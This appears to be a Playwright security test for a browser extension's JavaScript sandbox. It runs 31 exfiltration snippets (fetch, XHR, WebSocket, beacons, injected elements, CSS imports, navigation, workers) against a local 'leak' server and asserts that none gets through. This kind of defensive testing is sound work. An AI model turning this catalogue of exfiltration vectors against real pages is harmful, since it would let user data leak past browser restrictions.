import { test, expect } from '../setup/extension-context';
import http from 'http';

test.describe('Sandbox Real-Browser Network Exfiltration Security (SEC-02 Follow-up)', () => {
  let server: http.Server;
  let serverPort: number;
  let serverRequests: string[] = [];

  test.beforeAll(async () => {
    server = http.createServer((req, res) => {
      serverRequests.push(req.url || '');
      res.setHeader('Access-Control-Allow-Origin', '*');
      res.writeHead(200, { 'Content-Type': 'text/plain' });
      res.end('intercepted');
    });

    await new Promise<void>((resolve) => {
      server.listen(0, '127.0.0.1', () => {
        const addr = server.address() as { port: number };
        serverPort = addr.port;
        resolve();
      });
    });
  });

  test.afterAll(async () => {
    await new Promise<void>((resolve) => server.close(() => resolve()));
  });

  test.beforeEach(() => {
    serverRequests = [];
  });

  const getExfiltrationVectors = (leakHost: string) => [
    { name: 'fetch', code: `fetch("http://${leakHost}/leak-fetch").catch(() => {});` },
    { name: 'xhr', code: `try { var x = new XMLHttpRequest(); x.open("GET", "http://${leakHost}/leak-xhr"); x.send(); } catch(e){}` },
    { name: 'websocket', code: `try { new WebSocket("ws://${leakHost}/leak-websocket"); } catch(e){}` },
    { name: 'eventsource', code: `try { new EventSource("http://${leakHost}/leak-eventsource"); } catch(e){}` },
    { name: 'new-image-src', code: `try { new Image().src = "http://${leakHost}/leak-new-image"; } catch(e){}` },
    { name: 'sendbeacon', code: `try { navigator.sendBeacon("http://${leakHost}/leak-sendbeacon", "x"); } catch(e){}` },
    { name: 'img-element', code: `try { var img = document.createElement("img"); img.src = "http://${leakHost}/leak-img-element"; document.body.appendChild(img); } catch(e){}` },
    { name: 'script-element', code: `try { var s = document.createElement("script"); s.src = "http://${leakHost}/leak-script-element"; document.body.appendChild(s); } catch(e){}` },
    { name: 'link-stylesheet', code: `try { var l = document.createElement("link"); l.rel = "stylesheet"; l.href = "http://${leakHost}/leak-link-stylesheet"; document.head.appendChild(l); } catch(e){}` },
    { name: 'iframe-element', code: `try { var f = document.createElement("iframe"); f.src = "http://${leakHost}/leak-iframe-element"; document.body.appendChild(f); } catch(e){}` },
    { name: 'object-element', code: `try { var o = document.createElement("object"); o.data = "http://${leakHost}/leak-object-element"; document.body.appendChild(o); } catch(e){}` },
    { name: 'embed-element', code: `try { var em = document.createElement("embed"); em.src = "http://${leakHost}/leak-embed-element"; document.body.appendChild(em); } catch(e){}` },
    { name: 'css-import', code: `try { var st = document.createElement("style"); st.textContent = "@import url('http://${leakHost}/leak-css-import');"; document.head.appendChild(st); } catch(e){}` },
    { name: 'css-background-image', code: `try { var d = document.createElement("div"); d.style.backgroundImage = "url('http://${leakHost}/leak-css-bg');"; document.body.appendChild(d); } catch(e){}` },
    { name: 'link-prefetch', code: `try { var p = document.createElement("link"); p.rel = "prefetch"; p.href = "http://${leakHost}/leak-link-prefetch"; document.head.appendChild(p); } catch(e){}` },
    { name: 'link-preconnect', code: `try { var pc = document.createElement("link"); pc.rel = "preconnect"; pc.href = "http://${leakHost}/leak-link-preconnect"; document.head.appendChild(pc); } catch(e){}` },
    { name: 'link-dns-prefetch', code: `try { var dp = document.createElement("link"); dp.rel = "dns-prefetch"; dp.href = "http://${leakHost}/leak-link-dns-prefetch"; document.head.appendChild(dp); } catch(e){}` },
    { name: 'meta-refresh', code: `try { var m = document.createElement("meta"); m.httpEquiv = "refresh"; m.content = "0;url=http://${leakHost}/leak-meta-refresh"; document.head.appendChild(m); } catch(e){}` },
    { name: 'location-href', code: `try { window.location.href = "http://${leakHost}/leak-location-href"; } catch(e){}` },
    { name: 'location-assign', code: `try { window.location.assign("http://${leakHost}/leak-location-assign"); } catch(e){}` },
    { name: 'location-replace', code: `try { window.location.replace("http://${leakHost}/leak-location-replace"); } catch(e){}` },
    { name: 'window-open', code: `try { window.open("http://${leakHost}/leak-window-open", "_blank"); } catch(e){}` },
    { name: 'a-click', code: `try { var a = document.createElement("a"); a.href = "http://${leakHost}/leak-a-click"; document.body.appendChild(a); a.click(); } catch(e){}` },
    { name: 'form-submit', code: `try { var fm = document.createElement("form"); fm.action = "http://${leakHost}/leak-form-submit"; fm.method = "POST"; document.body.appendChild(fm); fm.submit(); } catch(e){}` },
    { name: 'top-nav', code: `try { window.top.location.href = "http://${leakHost}/leak-top-nav"; } catch(e){} try { window.parent.location.href = "http://${leakHost}/leak-parent-nav"; } catch(e){}` },
    { name: 'worker', code: `try { new Worker("http://${leakHost}/leak-worker"); } catch(e){}` },
    { name: 'shared-worker', code: `try { new SharedWorker("http://${leakHost}/leak-shared-worker"); } catch(e){}` },
    { name: 'service-worker', code: `try { navigator.serviceWorker.register("http://${leakHost}/leak-service-worker"); } catch(e){}` },
    { name: 'audio-element', code: `try { new Audio("http://${leakHost}/leak-audio"); } catch(e){}` },
    { name: 'video-element', code: `try { var v = document.createElement("video"); v.src = "http://${leakHost}/leak-video"; document.body.appendChild(v); } catch(e){}` },
    { name: 'svg-image', code: `try { var sImg = document.createElementNS("http://www.w3.org/2000/svg", "image"); sImg.setAttribute("href", "http://${leakHost}/leak-svg-image"); document.body.appendChild(sImg); } catch(e){}` },
  ];

  test('proves sandbox executes legitimate code while blocking all 31 exfiltration routes on test page', async ({ context }) => {
    const page = await context.newPage();
    await page.setContent(`<!DOCTYPE html>
<html>
<head>
<meta http-equiv="Content-Security-Policy" content="frame-src 'self' blob: data:; child-src 'self' blob: data:;">
</head>
<body><h1>Runner Test Page</h1></body>
</html>`);

    const leakHost = `127.0.0.1:${serverPort}`;

    const runInSandbox = async (code: string) => {
      return await page.evaluate(async (userCode) => {
        return new Promise<any>((resolve) => {
          const iframe = document.createElement('iframe');
          iframe.style.display = 'none';
          iframe.setAttribute('sandbox', 'allow-scripts');

          const cleanup = () => {
            window.removeEventListener('message', onMsg);
            if (iframe.parentNode) iframe.parentNode.removeChild(iframe);
          };

          const timeout = setTimeout(() => {
            cleanup();
            resolve({ timeout: true });
          }, 500);

          function onMsg(e: MessageEvent) {
            if (e.data && e.data.type === 'SANDBOX_READY') {
              iframe.contentWindow?.postMessage({
                type: 'SANDBOX_EXECUTE',
                executionId: 'test-exec-1',
                code: userCode,
              }, '*');
            } else if (e.data && e.data.type === 'SANDBOX_DONE') {
              clearTimeout(timeout);
              cleanup();
              resolve(e.data);
            }
          }

          window.addEventListener('message', onMsg);

          const sandboxHtml = `<!DOCTYPE html>
<html>
<head>
<meta http-equiv="Content-Security-Policy" content="default-src 'none'; script-src 'unsafe-inline' 'unsafe-eval'; connect-src 'none'; img-src 'none'; media-src 'none'; frame-src 'none'; font-src 'none'; form-action 'none'; base-uri 'none';">
<meta charset="utf-8">
</head>
<body>
<script>
(function() {
  try {
    window.fetch = function() { throw new Error('Network disabled'); };
    window.XMLHttpRequest = function() { throw new Error('Network disabled'); };
    window.WebSocket = function() { throw new Error('Network disabled'); };
    if (window.EventSource) window.EventSource = function() { throw new Error('Network disabled'); };
    if (typeof Image !== 'undefined') window.Image = function() { throw new Error('Network disabled'); };
    if (window.navigator) window.navigator.sendBeacon = function() { throw new Error('Network disabled'); };
    if (window.Worker) window.Worker = function() { throw new Error('Worker disabled'); };
    if (window.SharedWorker) window.SharedWorker = function() { throw new Error('SharedWorker disabled'); };
    if (window.open) window.open = function() { throw new Error('window.open disabled'); };
    try {
      window.location.assign = function() { throw new Error('Navigation disabled'); };
      window.location.replace = function() { throw new Error('Navigation disabled'); };
    } catch(e) {}
    document.addEventListener('click', function(e) {
      var el = e.target;
      while(el) {
        if (el.tagName === 'A') {
          e.preventDefault();
          e.stopPropagation();
          break;
        }
        el = el.parentElement;
      }
    }, true);
    document.addEventListener('submit', function(e) {
      e.preventDefault();
      e.stopPropagation();
    }, true);
  } catch(e) {}

  function handleInit(e) {
    if (e.source !== window.parent) return;
    var data = e.data;
    if (!data || data.type !== 'SANDBOX_EXECUTE') return;
    window.removeEventListener('message', handleInit);

    var execId = data.executionId;
    var userCode = typeof data.code === 'string' ? data.code : '';

    try {
      var fn = new Function('console', '"use strict";\\n' + userCode);
      var outcome = fn({ log: function(){}, info: function(){}, warn: function(){}, error: function(){} });
      window.parent.postMessage({ type: 'SANDBOX_DONE', executionId: execId, result: outcome }, '*');
    } catch(err) {
      window.parent.postMessage({ type: 'SANDBOX_DONE', executionId: execId, error: String(err) }, '*');
    }
  }

  window.addEventListener('message', handleInit);
  try {
    window.parent.postMessage({ type: 'SANDBOX_READY' }, '*');
  } catch(e) {}
})();
<\/script>
</body>
</html>`;

          iframe.srcdoc = sandboxHtml;
          document.body.appendChild(iframe);
        });
      }, code);
    };

    // 1. Verify normal execution works and returns valid computation
    const normalRun = await runInSandbox('return 21 * 2;');
    expect(normalRun.result).toBe(42);

    // 2. Probe all 31 vectors
    const exfiltrationVectors = getExfiltrationVectors(leakHost);
    for (const vector of exfiltrationVectors) {
      await runInSandbox(vector.code);
      await new Promise((r) => setTimeout(r, 60));
    }

    // 3. Invariant: ZERO network leaks reached the test server
    expect(serverRequests).toEqual([]);
    await page.close();
  });

  test('proves sandboxed extension page executes code with zero network leak in extension context', async ({ sidePanelPage, extensionId }) => {
    sidePanelPage.on('console', (msg) => {
      console.log('[EXT CONSOLE]:', msg.type(), msg.text());
    });
    const leakHost = `127.0.0.1:${serverPort}`;

    const runInExtensionSandbox = async (code: string) => {
      return await sidePanelPage.evaluate(async ({ userCode, extId }) => {
        return new Promise<any>((resolve) => {
          const iframe = document.createElement('iframe');
          iframe.style.display = 'none';
          iframe.setAttribute('sandbox', 'allow-scripts');

          const cleanup = () => {
            window.removeEventListener('message', onMsg);
            if (iframe.parentNode) iframe.parentNode.removeChild(iframe);
          };

          const timeout = setTimeout(() => {
            cleanup();
            resolve({ timeout: true });
          }, 1000);

          function onMsg(e: MessageEvent) {
            if (e.data && e.data.type === 'SANDBOX_READY') {
              iframe.contentWindow?.postMessage({
                type: 'SANDBOX_EXECUTE',
                executionId: 'test-exec-ext',
                code: userCode,
              }, '*');
            } else if (e.data && e.data.type === 'SANDBOX_DONE') {
              clearTimeout(timeout);
              cleanup();
              resolve(e.data);
            }
          }

          window.addEventListener('message', onMsg);
          iframe.src = `chrome-extension://${extId}/sandbox.html`;
          document.body.appendChild(iframe);
        });
      }, { userCode: code, extId: extensionId });
    };

    // 1. Verify legitimate code execution inside the declared sandbox page
    const normalRun = await runInExtensionSandbox('return 100 + 42;');
    console.log('EXT SANDBOX NORMAL RUN:', normalRun);
    expect(Number(normalRun.result)).toBe(142);

    // 2. Probe high-risk vectors (fetch, xhr, image, location self-nav, a-click, worker) inside extension sandbox
    const keyVectors = [
      `fetch("http://${leakHost}/ext-leak-fetch").catch(() => {});`,
      `try { var x = new XMLHttpRequest(); x.open("GET", "http://${leakHost}/ext-leak-xhr"); x.send(); } catch(e){}`,
      `try { new Image().src = "http://${leakHost}/ext-leak-img"; } catch(e){}`,
      `try { window.location.href = "http://${leakHost}/ext-leak-loc-href"; } catch(e){}`,
      `try { var a = document.createElement("a"); a.href = "http://${leakHost}/ext-leak-a"; document.body.appendChild(a); a.click(); } catch(e){}`,
      `try { new Worker("http://${leakHost}/ext-leak-worker"); } catch(e){}`,
    ];

    for (const vectorCode of keyVectors) {
      await runInExtensionSandbox(vectorCode);
      await new Promise((r) => setTimeout(r, 60));
    }

    // 3. Invariant: ZERO network leaks reached the test server
    expect(serverRequests).toEqual([]);
  });
});
